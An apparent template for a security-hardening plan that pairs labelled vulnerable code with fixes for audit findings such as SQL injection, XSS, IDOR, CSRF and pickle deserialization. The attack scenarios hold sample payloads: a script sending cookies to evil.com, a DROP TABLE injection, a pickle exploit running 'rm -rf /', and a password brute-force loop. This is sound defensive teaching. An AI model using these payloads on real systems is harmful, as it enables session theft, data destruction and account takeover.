# Specification: Security Hardening Initiative

**Type**: Formal Specification (Spec-Kit Style)
**Complexity**: Very High
**Time**: 1 week planning + 4 weeks implementation (team of 4)
**Workflow**: Level 3 (Comprehensive - BMAD Full)
**Status**: Example/Template
**Priority**: Critical (Security)

---

## Executive Summary

Comprehensive security audit and hardening of application infrastructure following discovery of potential vulnerabilities during routine security review.

**Business Value**:
- **Risk Mitigation**: Prevent potential data breach (estimated impact: $2M+ in damages/fines)
- **Compliance**: Meet SOC 2 Type II requirements for Q2 audit
- **Customer Trust**: Demonstrate security commitment to enterprise customers
- **Competitive Advantage**: Security certification enables enterprise sales

**Trigger Event**:
- Third-party security audit identified 23 vulnerabilities (8 high, 15 medium)
- SOC 2 audit scheduled for Q2 (90 days)
- Enterprise customer blocked sale pending security certification

**Success Criteria**:
- [ ] All high-severity vulnerabilities remediated
- [ ] 80%+ medium-severity vulnerabilities remediated
- [ ] SOC 2 Type II audit passed
- [ ] Automated security scanning in CI/CD
- [ ] Security runbook documented

---

## Constitutional Compliance

This specification adheres to all 9 constitutional principles:

- [x] **Article 1**: Specification-first (this comprehensive spec)
- [x] **Article 2**: Test-first (security tests before implementation)
- [x] **Article 3**: Simplicity (proven security patterns, no over-engineering)
- [x] **Article 4**: Validation gates (security review at each phase)
- [x] **Article 5**: Context preservation (security decisions saved to mem0)
- [x] **Article 6**: Autonomous execution (comprehensive remediation plans)
- [x] **Article 7**: Quality non-negotiable (security is quality)
- [x] **Article 8**: Security-first (this entire spec is security-focused)
- [x] **Article 9**: Continuous learning (security retrospective and runbook)

---

## Part 1: Context & Threat Assessment

### 1.1 Current Security Posture

**Security Audit Results** (2024-01-15):

**High-Severity Issues (8)**:
1. ❌ **SQL Injection**: Raw SQL in admin dashboard reports
2. ❌ **XSS Vulnerability**: User-generated content not sanitized
3. ❌ **Authentication Bypass**: JWT secret in source code
4. ❌ **Insufficient Access Control**: Users can access other users' data
5. ❌ **Sensitive Data Exposure**: API returns password hashes
6. ❌ **CSRF Vulnerability**: No CSRF tokens on state-changing operations
7. ❌ **Insecure Deserialization**: Pickle usage in Python microservice
8. ❌ **Missing Rate Limiting**: Brute force attacks possible

**Medium-Severity Issues (15)**:
9. ⚠️ Passwords stored with weak hashing (bcrypt rounds=4, should be 12)
10. ⚠️ No HTTPS enforcement (HTTP still accessible)
11. ⚠️ Session tokens don't expire
12. ⚠️ CORS allows all origins (`*`)
13. ⚠️ No Content Security Policy (CSP) headers
14. ⚠️ Verbose error messages expose stack traces
15. ⚠️ No input length limits (DoS via large payloads)
16. ⚠️ Outdated dependencies with known CVEs
17. ⚠️ No security headers (HSTS, X-Frame-Options, etc.)
18. ⚠️ API keys in environment variables (not rotated)
19. ⚠️ Logs contain sensitive data (passwords, tokens)
20. ⚠️ No security monitoring/alerting
21. ⚠️ Database credentials in plain text config files
22. ⚠️ Missing audit trails for privileged operations
23. ⚠️ No encryption at rest for sensitive data

**Existing Security Measures** (Keep):
- ✅ JWT authentication (implementation flawed but pattern good)
- ✅ Prisma ORM (prevents most SQL injection)
- ✅ HTTPS available (not enforced)
- ✅ Regular backups
- ✅ Role-based access control (implementation incomplete)

### 1.2 Threat Model

**Assets to Protect**:
1. **User Data**: PII (name, email, phone, address)
2. **Financial Data**: Payment info (Stripe tokens, not raw cards)
3. **Business Data**: Orders, transaction history
4. **Authentication**: User credentials, JWT secrets
5. **API Keys**: Third-party service credentials

**Threat Actors**:
1. **External Attackers**: Opportunistic hackers, bots
2. **Malicious Users**: Competitors, fraudsters
3. **Compromised Accounts**: Stolen credentials
4. **Insider Threats**: Disgruntled employees (low probability)

**Attack Vectors**:
1. **Web Application**: XSS, CSRF, SQL injection
2. **API**: Authentication bypass, data exfiltration
3. **Network**: Man-in-the-middle (if HTTPS not enforced)
4. **Dependencies**: Supply chain attacks, vulnerable libraries
5. **Social Engineering**: Phishing (out of scope for this spec)

**Impact Assessment**:
```
Critical: Data breach affecting >1000 users
High: Unauthorized access to admin functions
Medium: Service disruption, data modification
Low: Information disclosure (non-sensitive)
```

### 1.3 Compliance Requirements

**SOC 2 Type II** (required for Q2 audit):
- ✅ Access controls (RBAC)
- ✅ Encryption (in transit and at rest)
- ✅ Change management (audit trails)
- ✅ Monitoring (security events)
- ✅ Incident response (documented procedures)

**GDPR** (EU customers):
- ✅ Data encryption
- ✅ Access controls
- ✅ Data retention policies
- ✅ Breach notification procedures

**PCI DSS** (payment processing via Stripe):
- ✅ No card data storage (Stripe handles this)
- ✅ Secure API calls to Stripe
- ✅ Access controls
- ✅ Logging and monitoring

### 1.4 Scope

**In Scope**:
- ✅ Remediate all 8 high-severity vulnerabilities
- ✅ Remediate 12+ medium-severity vulnerabilities (80%)
- ✅ Implement automated security scanning
- ✅ Security monitoring and alerting
- ✅ Security documentation and runbook
- ✅ Team security training

**Out of Scope** (Future Work):
- ❌ Penetration testing (scheduled for Month 2)
- ❌ Bug bounty program (scheduled for Month 3)
- ❌ Security incident response team (hire in Q2)
- ❌ Advanced threat detection (SIEM implementation in Q3)
- ❌ Physical security (datacenter handled by AWS)

---

## Part 2: Remediation Plan

### 2.1 High-Severity Vulnerabilities (Must Fix)

#### Issue #1: SQL Injection in Admin Dashboard

**Current State**:
```python
# ❌ VULNERABLE CODE
def get_report(request):
    date_range = request.GET.get('date_range')
    query = f"SELECT * FROM orders WHERE created_at > '{date_range}'"
    return db.execute(query)  # SQL injection vulnerability!
```

**Attack Scenario**:
```
GET /admin/reports?date_range=2024-01-01' OR '1'='1
→ Returns ALL orders (bypasses date filter)

GET /admin/reports?date_range=2024-01-01'; DROP TABLE orders; --
→ Deletes entire orders table!
```

**Remediation**:
```python
# ✅ SECURE CODE
def get_report(request):
    date_range = request.GET.get('date_range')

    # Validate input
    try:
        date_obj = datetime.strptime(date_range, '%Y-%m-%d')
    except ValueError:
        return JsonResponse({'error': 'Invalid date format'}, status=400)

    # Use parameterized query (ORM)
    orders = Order.objects.filter(created_at__gt=date_obj)
    return JsonResponse({'data': list(orders.values())})
```

**Validation**:
```bash
# Automated test
pytest tests/security/test_sql_injection.py

# Manual test
curl "http://localhost:8000/admin/reports?date_range=2024-01-01'%20OR%20'1'='1"
# Should return 400 error, not all orders
```

**Timeline**: 2 days
**Owner**: Backend team

---

#### Issue #2: XSS Vulnerability in User Comments

**Current State**:
```typescript
// ❌ VULNERABLE CODE
function CommentList({ comments }) {
  return (
    <div>
      {comments.map(comment => (
        <div dangerouslySetInnerHTML={{ __html: comment.text }} />
        // XSS vulnerability: unsanitized HTML!
      ))}
    </div>
  );
}
```

**Attack Scenario**:
```javascript
// Attacker posts comment:
"Great product! <script>
  fetch('https://evil.com/steal?cookie=' + document.cookie)
</script>"

// When other users view comments:
// → Cookie stolen, session hijacked
```

**Remediation**:
```typescript
// ✅ SECURE CODE
import DOMPurify from 'dompurify';

function CommentList({ comments }) {
  return (
    <div>
      {comments.map(comment => (
        <div>
          {/* Option 1: Plain text (safest) */}
          {comment.text}

          {/* Option 2: Sanitized HTML (if rich text needed) */}
          <div dangerouslySetInnerHTML={{
            __html: DOMPurify.sanitize(comment.text)
          }} />
        </div>
      ))}
    </div>
  );
}
```

**Validation**:
```bash
# Automated test
npm test -- tests/security/xss.test.ts

# Manual test
# 1. Post comment with: <script>alert('XSS')</script>
# 2. View comments page
# 3. Should see literal text, not alert
```

**Timeline**: 3 days (multiple components affected)
**Owner**: Frontend team

---

#### Issue #3: JWT Secret in Source Code

**Current State**:
```typescript
// ❌ VULNERABLE CODE (in git history!)
const JWT_SECRET = 'my-super-secret-key-12345';

function signToken(userId: string) {
  return jwt.sign({ userId }, JWT_SECRET);
}
```

**Attack Scenario**:
```
1. Attacker finds JWT_SECRET in GitHub repo
2. Attacker forges JWT with admin userId
3. Attacker gains admin access
```

**Remediation**:
```typescript
// ✅ SECURE CODE
// 1. Move secret to environment variable
const JWT_SECRET = process.env.JWT_SECRET;

if (!JWT_SECRET) {
  throw new Error('JWT_SECRET environment variable required');
}

function signToken(userId: string) {
  return jwt.sign({ userId }, JWT_SECRET, {
    expiresIn: '15m',  // Short-lived tokens
    issuer: 'myapp',
    audience: 'myapp-users'
  });
}

// 2. Rotate JWT secret immediately
// Generate new secret:
openssl rand -base64 32
// Update JWT_SECRET in all environments

// 3. Invalidate all existing tokens
// (Force re-login for all users)
```

**Additional Steps**:
```bash
# Remove secret from git history
git filter-branch --force --index-filter \
  "git rm --cached --ignore-unmatch src/auth/secret.ts" \
  --prune-empty --tag-name-filter cat -- --all

# Scan for other secrets in repo
npm install -g truffleHog
truffleHog --regex --entropy=True .
```

**Validation**:
```bash
# Verify secret not in code
grep -r "JWT_SECRET.*=" src/
# Should return no hardcoded secrets

# Verify secret loaded from env
npm run dev
# Should fail with error if JWT_SECRET not set
```

**Timeline**: 1 day (urgent!)
**Owner**: DevOps + Backend team

---

#### Issue #4: Insufficient Access Control (IDOR)

**Current State**:
```typescript
// ❌ VULNERABLE CODE
app.get('/api/orders/:id', authenticate, async (req, res) => {
  const order = await prisma.order.findUnique({
    where: { id: req.params.id }
  });

  // No authorization check!
  // Any authenticated user can view any order
  res.json(order);
});
```

**Attack Scenario**:
```
1. User A (userId=1) creates order (orderId=100)
2. User B (userId=2) requests /api/orders/100
3. User B sees User A's order (IDOR vulnerability)
```

**Remediation**:
```typescript
// ✅ SECURE CODE
app.get('/api/orders/:id', authenticate, async (req, res) => {
  const order = await prisma.order.findUnique({
    where: { id: req.params.id }
  });

  if (!order) {
    return res.status(404).json({ error: 'Order not found' });
  }

  // Authorization check
  if (order.userId !== req.user.id && req.user.role !== 'admin') {
    return res.status(403).json({
      error: 'Forbidden: You cannot access this order'
    });
  }

  res.json(order);
});

// Better: Filter in query
app.get('/api/orders/:id', authenticate, async (req, res) => {
  const order = await prisma.order.findFirst({
    where: {
      id: req.params.id,
      // Users can only see their own orders
      ...(req.user.role !== 'admin' && { userId: req.user.id })
    }
  });

  if (!order) {
    return res.status(404).json({ error: 'Order not found' });
  }

  res.json(order);
});
```

**Apply to All Resources**:
```typescript
// Create reusable authorization middleware
function requireOwnership(resourceType: 'order' | 'user' | 'address') {
  return async (req, res, next) => {
    const resource = await getResource(resourceType, req.params.id);

    if (!resource) {
      return res.status(404).json({ error: 'Not found' });
    }

    if (resource.userId !== req.user.id && req.user.role !== 'admin') {
      return res.status(403).json({ error: 'Forbidden' });
    }

    req.resource = resource;
    next();
  };
}

// Usage
app.get('/api/orders/:id', authenticate, requireOwnership('order'), (req, res) => {
  res.json(req.resource);
});
```

**Validation**:
```bash
# Automated test
npm test -- tests/security/authorization.test.ts

# Manual test
# 1. Login as User A, create order (note orderId)
# 2. Login as User B, try to access User A's order
# Should return 404 or 403, not order data
```

**Timeline**: 5 days (affects many endpoints)
**Owner**: Backend team

---

#### Issue #5: Sensitive Data Exposure

**Current State**:
```typescript
// ❌ VULNERABLE CODE
app.get('/api/users/:id', authenticate, async (req, res) => {
  const user = await prisma.user.findUnique({
    where: { id: req.params.id }
  });

  // Returns ALL fields, including password hash!
  res.json(user);
});

// Response:
{
  "id": "user_123",
  "email": "user@example.com",
  "password": "$2b$10$abcdef...",  // ❌ Password hash exposed!
  "name": "John Doe"
}
```

**Attack Scenario**:
```
1. Attacker gets user data via API
2. Attacker extracts password hash
3. Attacker attempts offline brute force
4. If weak password, attacker gains access
```

**Remediation**:
```typescript
// ✅ SECURE CODE
app.get('/api/users/:id', authenticate, async (req, res) => {
  const user = await prisma.user.findUnique({
    where: { id: req.params.id },
    select: {
      id: true,
      email: true,
      name: true,
      role: true,
      createdAt: true,
      // password: false (omit sensitive fields)
    }
  });

  res.json(user);
});

// Better: Use DTO (Data Transfer Object)
class UserPublicDto {
  id: string;
  email: string;
  name: string;
  role: string;
  createdAt: Date;

  static fromEntity(user: User): UserPublicDto {
    return {
      id: user.id,
      email: user.email,
      name: user.name,
      role: user.role,
      createdAt: user.createdAt
    };
  }
}

app.get('/api/users/:id', authenticate, async (req, res) => {
  const user = await prisma.user.findUnique({
    where: { id: req.params.id }
  });

  res.json(UserPublicDto.fromEntity(user));
});
```

**Validation**:
```bash
# Automated test
npm test -- tests/security/data-exposure.test.ts

# Manual test
curl http://localhost:3000/api/users/user_123 -H "Authorization: Bearer $TOKEN"
# Verify response does NOT contain password field
```

**Timeline**: 3 days
**Owner**: Backend team

---

#### Issue #6: CSRF Vulnerability

**Current State**:
```typescript
// ❌ VULNERABLE CODE
app.post('/api/orders', authenticate, async (req, res) => {
  // No CSRF protection
  const order = await createOrder(req.user.id, req.body);
  res.json(order);
});
```

**Attack Scenario**:
```html
<!-- Attacker's malicious website -->
<html>
<body>
  <script>
    // Victim is logged into our site (has valid JWT in localStorage)
    fetch('https://oursite.com/api/orders', {
      method: 'POST',
      headers: {
        'Authorization': 'Bearer ' + localStorage.getItem('token'),
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        // Attacker's order details
        items: [{ productId: 'expensive_item', quantity: 100 }],
        shippingAddress: 'attacker_address'
      })
    });
  </script>
</body>
</html>

<!-- Victim visits attacker's site while logged in → order created! -->
```

**Remediation**:
```typescript
// ✅ SECURE CODE

// Option 1: SameSite cookies (best for session-based auth)
res.cookie('token', jwt, {
  httpOnly: true,
  secure: true,
  sameSite: 'strict'  // Prevents CSRF
});

// Option 2: CSRF tokens (for JWT in localStorage)
import csurf from 'csurf';

const csrfProtection = csurf({
  cookie: true,
  value: (req) => req.headers['x-csrf-token']
});

app.post('/api/orders', authenticate, csrfProtection, async (req, res) => {
  const order = await createOrder(req.user.id, req.body);
  res.json(order);
});

// Client must include CSRF token:
// 1. Get token: GET /api/csrf-token
// 2. Include in request: X-CSRF-Token header

// Option 3: Double Submit Cookie pattern
// (Token in cookie AND header, server verifies they match)
```

**Validation**:
```bash
# Automated test
npm test -- tests/security/csrf.test.ts

# Manual test
# 1. Try POST without CSRF token
curl -X POST http://localhost:3000/api/orders \
  -H "Authorization: Bearer $TOKEN"
# Should return 403 Forbidden

# 2. Try POST with CSRF token
curl -X POST http://localhost:3000/api/orders \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-CSRF-Token: $CSRF_TOKEN"
# Should succeed
```

**Timeline**: 4 days
**Owner**: Backend + Frontend team

---

#### Issue #7: Insecure Deserialization (Python Service)

**Current State**:
```python
# ❌ VULNERABLE CODE (Python microservice)
import pickle

def process_job(job_data):
    # Deserialize job from Redis queue
    job = pickle.loads(job_data)  # Remote code execution vulnerability!
    return process(job)
```

**Attack Scenario**:
```python
# Attacker injects malicious pickle:
import pickle
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ('rm -rf /',))  # Delete everything!

malicious_pickle = pickle.dumps(Exploit())
redis.lpush('job_queue', malicious_pickle)
# When worker processes job → code executes!
```

**Remediation**:
```python
# ✅ SECURE CODE
import json

def process_job(job_data):
    # Use JSON instead of pickle
    job = json.loads(job_data)

    # Validate schema
    if not validate_job_schema(job):
        raise ValueError('Invalid job schema')

    return process(job)

# Alternative: Use msgpack (faster than JSON, safer than pickle)
import msgpack

def process_job(job_data):
    job = msgpack.unpackb(job_data, raw=False)
    return process(job)
```

**Validation**:
```bash
# Automated test
pytest tests/security/test_deserialization.py

# Manual test
python -c "import pickle; pickle.dumps(lambda: print('pwned'))" | \
  redis-cli -x LPUSH job_queue
# Should fail with error, not execute code
```

**Timeline**: 2 days
**Owner**: Data team (Python microservice)

---

#### Issue #8: Missing Rate Limiting

**Current State**:
```typescript
// ❌ VULNERABLE CODE
app.post('/api/auth/login', async (req, res) => {
  const { email, password } = req.body;

  // No rate limiting!
  // Attacker can try millions of passwords
  const user = await authenticateUser(email, password);

  if (user) {
    const token = generateToken(user);
    res.json({ token });
  } else {
    res.status(401).json({ error: 'Invalid credentials' });
  }
});
```

**Attack Scenario**:
```python
# Brute force script
import requests

passwords = open('rockyou.txt').readlines()  # 14 million passwords

for password in passwords:
    response = requests.post('https://api.example.com/auth/login', json={
        'email': 'victim@example.com',
        'password': password.strip()
    })

    if response.status_code == 200:
        print(f'Password found: {password}')
        break

# Without rate limiting, this runs unthrottled!
```

**Remediation**:
```typescript
// ✅ SECURE CODE
import rateLimit from 'express-rate-limit';
import RedisStore from 'rate-limit-redis';
import Redis from 'ioredis';

const redis = new Redis(process.env.REDIS_URL);

// Strict rate limit for authentication endpoints
const authLimiter = rateLimit({
  store: new RedisStore({
    client: redis,
    prefix: 'rl:auth:'
  }),
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 5, // 5 attempts per 15 minutes
  message: {
    error: 'Too many login attempts, please try again later'
  },
  standardHeaders: true,
  legacyHeaders: false,
  keyGenerator: (req) => {
    // Rate limit by IP + email
    return `${req.ip}:${req.body.email}`;
  }
});

app.post('/api/auth/login', authLimiter, async (req, res) => {
  const { email, password } = req.body;

  const user = await authenticateUser(email, password);

  if (user) {
    const token = generateToken(user);
    res.json({ token });
  } else {
    res.status(401).json({ error: 'Invalid credentials' });
  }
});

// Global rate limit (all endpoints)
const globalLimiter = rateLimit({
  store: new RedisStore({
    client: redis,
    prefix: 'rl:global:'
  }),
  windowMs: 60 * 1000, // 1 minute
  max: 100, // 100 requests per minute
  keyGenerator: (req) => {
    // Rate limit by user ID (authenticated) or IP (anonymous)
    return req.user?.id || req.ip;
  }
});

app.use('/api', globalLimiter);
```

**Validation**:
```bash
# Automated test
npm test -- tests/security/rate-limiting.test.ts

# Manual test
for i in {1..10}; do
  curl -X POST http://localhost:3000/api/auth/login \
    -H "Content-Type: application/json" \
    -d '{"email":"test@example.com","password":"wrong"}'
  echo ""
done
# 6th request should return 429 Too Many Requests
```

**Timeline**: 3 days
**Owner**: Backend + DevOps team

---

### 2.2 Medium-Severity Vulnerabilities (Fix 12+/15)

#### Issue #9: Weak Password Hashing

**Current**: bcrypt with 4 rounds (too fast, brute-forceable)
**Fix**: Increase to 12 rounds

```typescript
// ❌ Current
const hash = await bcrypt.hash(password, 4);

// ✅ Fixed
const hash = await bcrypt.hash(password, 12);
```

**Timeline**: 1 day

---

#### Issue #10: No HTTPS Enforcement

**Current**: HTTP and HTTPS both accessible
**Fix**: Redirect HTTP → HTTPS

```typescript
app.use((req, res, next) => {
  if (req.headers['x-forwarded-proto'] !== 'https' && process.env.NODE_ENV === 'production') {
    return res.redirect(`https://${req.headers.host}${req.url}`);
  }
  next();
});
```

**Timeline**: 1 day

---

#### Issue #11: Session Tokens Don't Expire

**Current**: JWT never expires
**Fix**: 15-min access token + 7-day refresh token

```typescript
const accessToken = jwt.sign({ userId }, JWT_SECRET, { expiresIn: '15m' });
const refreshToken = jwt.sign({ userId }, REFRESH_SECRET, { expiresIn: '7d' });
```

**Timeline**: 2 days

---

#### Issue #12: CORS Allows All Origins

**Current**: `Access-Control-Allow-Origin: *`
**Fix**: Whitelist specific origins

```typescript
import cors from 'cors';

app.use(cors({
  origin: [
    'https://example.com',
    'https://app.example.com',
    ...(process.env.NODE_ENV === 'development' ? ['http://localhost:3000'] : [])
  ],
  credentials: true
}));
```

**Timeline**: 1 day

---

#### Issue #13: No Content Security Policy

**Fix**: Add CSP headers

```typescript
import helmet from 'helmet';

app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'", "'unsafe-inline'"],
    styleSrc: ["'self'", "'unsafe-inline'"],
    imgSrc: ["'self'", "data:", "https:"],
    connectSrc: ["'self'", "https://api.stripe.com"],
    fontSrc: ["'self'", "https://fonts.gstatic.com"],
    objectSrc: ["'none'"],
    mediaSrc: ["'self'"],
    frameSrc: ["'none'"],
  }
}));
```

**Timeline**: 2 days (test all pages)

---

#### Issue #14: Verbose Error Messages

**Current**: Stack traces in production
**Fix**: Generic errors in production, detailed in logs

```typescript
app.use((err, req, res, next) => {
  console.error(err.stack); // Log full error

  if (process.env.NODE_ENV === 'production') {
    res.status(500).json({
      error: 'Internal server error' // Generic message
    });
  } else {
    res.status(500).json({
      error: err.message,
      stack: err.stack // Only in development
    });
  }
});
```

**Timeline**: 1 day

---

#### Issue #15: No Input Length Limits

**Fix**: Add request size limits

```typescript
app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true, limit: '1mb' }));
```

**Timeline**: 1 day

---

#### Issue #16: Outdated Dependencies

**Fix**: Update dependencies, enable Dependabot

```bash
npm audit fix
npm update

# Enable Dependabot in GitHub:
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule:
      interval: "weekly"
    open-pull-requests-limit: 10
```

**Timeline**: 2 days (test after updates)

---

#### Issue #17: Missing Security Headers

**Fix**: Add security headers

```typescript
import helmet from 'helmet';

app.use(helmet({
  hsts: {
    maxAge: 31536000,
    includeSubDomains: true,
    preload: true
  },
  frameguard: { action: 'deny' },
  xssFilter: true,
  noSniff: true,
  referrerPolicy: { policy: 'same-origin' }
}));
```

**Timeline**: 1 day

---

#### Issue #18: API Keys in Environment Variables

**Fix**: Use secrets manager (AWS Secrets Manager, HashiCorp Vault)

```typescript
import { SecretsManagerClient, GetSecretValueCommand } from "@aws-sdk/client-secrets-manager";

const client = new SecretsManagerClient({ region: "us-east-1" });

async function getSecret(secretName: string) {
  const response = await client.send(
    new GetSecretValueCommand({ SecretId: secretName })
  );
  return JSON.parse(response.SecretString);
}

const stripeKey = await getSecret('prod/stripe/api-key');
```

**Timeline**: 3 days (infrastructure setup)

---

#### Issue #19: Logs Contain Sensitive Data

**Fix**: Sanitize logs

```typescript
function sanitizeForLog(data: any) {
  const sensitive = ['password', 'token', 'apiKey', 'secret', 'creditCard'];

  if (typeof data !== 'object') return data;

  const sanitized = { ...data };
  for (const key in sanitized) {
    if (sensitive.some(s => key.toLowerCase().includes(s))) {
      sanitized[key] = '[REDACTED]';
    }
  }
  return sanitized;
}

logger.info('User logged in', sanitizeForLog(user));
```

**Timeline**: 2 days

---

#### Issue #20: No Security Monitoring

**Fix**: Set up security alerts

```typescript
import Sentry from '@sentry/node';

Sentry.init({
  dsn: process.env.SENTRY_DSN,
  environment: process.env.NODE_ENV,
  beforeSend(event, hint) {
    // Alert on security events
    if (event.tags?.security) {
      notifySecurityTeam(event);
    }
    return event;
  }
});

// Log security events
function logSecurityEvent(type: string, details: any) {
  Sentry.captureMessage(`Security: ${type}`, {
    level: 'warning',
    tags: { security: true, type },
    extra: details
  });
}

// Usage
app.use((err, req, res, next) => {
  if (err.name === 'UnauthorizedError') {
    logSecurityEvent('unauthorized_access', {
      ip: req.ip,
      path: req.path,
      user: req.user?.id
    });
  }
  next(err);
});
```

**Timeline**: 3 days

---

#### Issue #21: Database Credentials in Plain Text

**Fix**: Use environment variables + secrets manager

**Timeline**: 1 day (already covered by #18)

---

#### Issue #22: Missing Audit Trails

**Fix**: Log privileged operations

```typescript
async function auditLog(action: string, userId: string, details: any) {
  await prisma.auditLog.create({
    data: {
      action,
      userId,
      details: JSON.stringify(details),
      ip: details.ip,
      userAgent: details.userAgent,
      timestamp: new Date()
    }
  });
}

// Usage
app.delete('/api/users/:id', authenticate, requireAdmin, async (req, res) => {
  await prisma.user.delete({ where: { id: req.params.id } });

  await auditLog('user_deleted', req.user.id, {
    deletedUserId: req.params.id,
    ip: req.ip,
    userAgent: req.headers['user-agent']
  });

  res.json({ success: true });
});
```

**Timeline**: 3 days

---

#### Issue #23: No Encryption at Rest

**Fix**: Enable database encryption (PostgreSQL)

```bash
# In RDS or Railway:
# Enable encryption at rest (checkbox in console)

# For existing database:
# 1. Take snapshot
# 2. Copy snapshot with encryption enabled
# 3. Restore from encrypted snapshot
# 4. Update connection string
```

**Timeline**: 2 days (includes testing)

---

### 2.3 Implementation Timeline

**Week 1: High-Severity (Urgent)**
- Day 1: #3 (JWT secret), #8 (Rate limiting)
- Day 2-3: #1 (SQL injection), #2 (XSS)
- Day 4-5: #4 (Access control)

**Week 2: High-Severity (Continued)**
- Day 1-2: #5 (Data exposure), #7 (Deserialization)
- Day 3-4: #6 (CSRF)
- Day 5: Testing and validation

**Week 3: Medium-Severity (Part 1)**
- #9 (Password hashing)
- #10 (HTTPS enforcement)
- #11 (Token expiration)
- #12 (CORS)
- #13 (CSP)
- #14 (Error messages)
- #15 (Input limits)
- #17 (Security headers)

**Week 4: Medium-Severity (Part 2) + Infrastructure**
- #16 (Dependencies)
- #18 (Secrets management)
- #19 (Log sanitization)
- #20 (Security monitoring)
- #22 (Audit trails)
- #23 (Encryption at rest)

---

## Part 3: Automated Security Scanning

### 3.1 CI/CD Integration

**Tools to Add**:
1. **Snyk**: Dependency vulnerability scanning
2. **ESLint Security Plugin**: Static code analysis
3. **npm audit**: Built-in dependency checks
4. **OWASP ZAP**: Dynamic application security testing
5. **Trivy**: Container image scanning

**GitHub Actions Workflow**:
```yaml
# .github/workflows/security.yml

name: Security Checks

on:
  push:
    branches: [main, develop]
  pull_request:
    branches: [main]
  schedule:
    - cron: '0 0 * * 0'  # Weekly scan

jobs:
  dependency-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3

      - name: Run Snyk
        uses: snyk/actions/node@master
        env:
          SNYK_TOKEN: ${{ secrets.SNYK_TOKEN }}
        with:
          args: --severity-threshold=high

      - name: npm audit
        run: npm audit --audit-level=high

  static-analysis:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3

      - name: ESLint Security
        run: |
          npm install
          npx eslint . --ext .ts,.tsx \
            --plugin security \
            --rule 'security/detect-object-injection: error'

  secrets-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
        with:
          fetch-depth: 0

      - name: TruffleHog Scan
        uses: trufflesecurity/trufflehog@main
        with:
          path: ./
          base: main
          head: HEAD

  container-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3

      - name: Build Docker image
        run: docker build -t myapp:${{ github.sha }} .

      - name: Trivy scan
        uses: aquasecurity/trivy-action@master
        with:
          image-ref: myapp:${{ github.sha }}
          format: 'sarif'
          output: 'trivy-results.sarif'
          severity: 'CRITICAL,HIGH'

      - name: Upload results
        uses: github/codeql-action/upload-sarif@v2
        with:
          sarif_file: 'trivy-results.sarif'

  dynamic-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3

      - name: Start application
        run: |
          docker-compose up -d
          sleep 30

      - name: OWASP ZAP Baseline Scan
        uses: zaproxy/action-baseline@v0.7.0
        with:
          target: 'http://localhost:3000'
          rules_file_name: '.zap/rules.tsv'
          cmd_options: '-a'
```

### 3.2 Pre-commit Hooks

```bash
# Install husky
npm install --save-dev husky

# Add pre-commit hook
cat > .husky/pre-commit <<'EOF'
#!/bin/sh
. "$(dirname "$0")/_/husky.sh"

# Security checks before commit
echo "Running security checks..."

# Check for secrets
npx trufflehog --json --regex --entropy=True . | grep -v "trufflehog"
if [ $? -eq 0 ]; then
  echo "❌ Secrets detected! Commit aborted."
  exit 1
fi

# Check for common vulnerabilities
npx eslint . --ext .ts,.tsx --plugin security --quiet
if [ $? -ne 0 ]; then
  echo "❌ Security issues detected! Commit aborted."
  exit 1
fi

echo "✅ Security checks passed"
EOF

chmod +x .husky/pre-commit
```

---

## Part 4: Security Monitoring & Incident Response

### 4.1 Monitoring Setup

**Alerts to Configure**:
1. Multiple failed login attempts (>10 in 5 min)
2. Rate limit exceeded (>100/min for single IP)
3. Unauthorized access attempts (403/401 errors)
4. Admin actions (user deletion, role changes)
5. Database query errors (potential SQL injection attempts)
6. Unusual traffic patterns (sudden spike)

**Example Alert**:
```typescript
// Monitor failed logins
let failedLogins = new Map<string, number>();

app.post('/api/auth/login', async (req, res) => {
  const { email } = req.body;

  const user = await authenticateUser(req.body);

  if (!user) {
    // Track failed attempts
    const count = (failedLogins.get(email) || 0) + 1;
    failedLogins.set(email, count);

    // Alert if >10 failures in 5 minutes
    if (count > 10) {
      alertSecurityTeam({
        type: 'brute_force_attempt',
        email,
        ip: req.ip,
        count
      });
    }

    return res.status(401).json({ error: 'Invalid credentials' });
  }

  // Clear on success
  failedLogins.delete(email);

  res.json({ token: generateToken(user) });
});

// Clear old entries every 5 minutes
setInterval(() => {
  failedLogins.clear();
}, 5 * 60 * 1000);
```

### 4.2 Incident Response Playbook

**Severity Levels**:
- **P0 (Critical)**: Active data breach, system compromise
- **P1 (High)**: Vulnerability being exploited
- **P2 (Medium)**: Suspicious activity detected
- **P3 (Low)**: Policy violation

**P0 Response (Data Breach)**:
1. **Immediate** (0-15 min):
   - Isolate affected systems
   - Preserve logs and evidence
   - Notify security lead and CTO
2. **Short-term** (15 min-1 hour):
   - Assess scope of breach
   - Begin forensic analysis
   - Prepare internal communication
3. **Communication** (1-24 hours):
   - Notify affected users (if PII exposed)
   - Prepare public statement (if required)
   - File breach reports (GDPR: 72 hours)
4. **Remediation** (24-72 hours):
   - Patch vulnerability
   - Force password resets (if credentials compromised)
   - Implement additional monitoring
5. **Post-Mortem** (1 week):
   - Root cause analysis
   - Update security procedures
   - Train team on lessons learned

**P1 Response (Active Exploit)**:
1. Block attacker (IP ban, account suspension)
2. Patch vulnerability immediately
3. Review logs for other exploitation attempts
4. Notify security team
5. Document incident

---

## Part 5: Training & Documentation

### 5.1 Security Training for Team

**Topics**:
1. **OWASP Top 10** (2-hour workshop)
2. **Secure Coding Practices** (1-hour workshop)
3. **Incident Response** (1-hour workshop)
4. **Social Engineering Awareness** (1-hour workshop)

**Schedule**:
- Week 1: OWASP Top 10 + Secure Coding
- Week 3: Incident Response
- Week 4: Social Engineering

**Certification**: OWASP Secure Coding Practices (optional)

### 5.2 Security Runbook

**To Create**:
```
docs/security/
├── README.md                    # Security overview
├── runbook.md                   # Incident response procedures
├── secure-coding-guidelines.md  # Coding standards
├── vulnerability-disclosure.md  # How users report vulnerabilities
└── audit-checklist.md           # Monthly security audit checklist
```

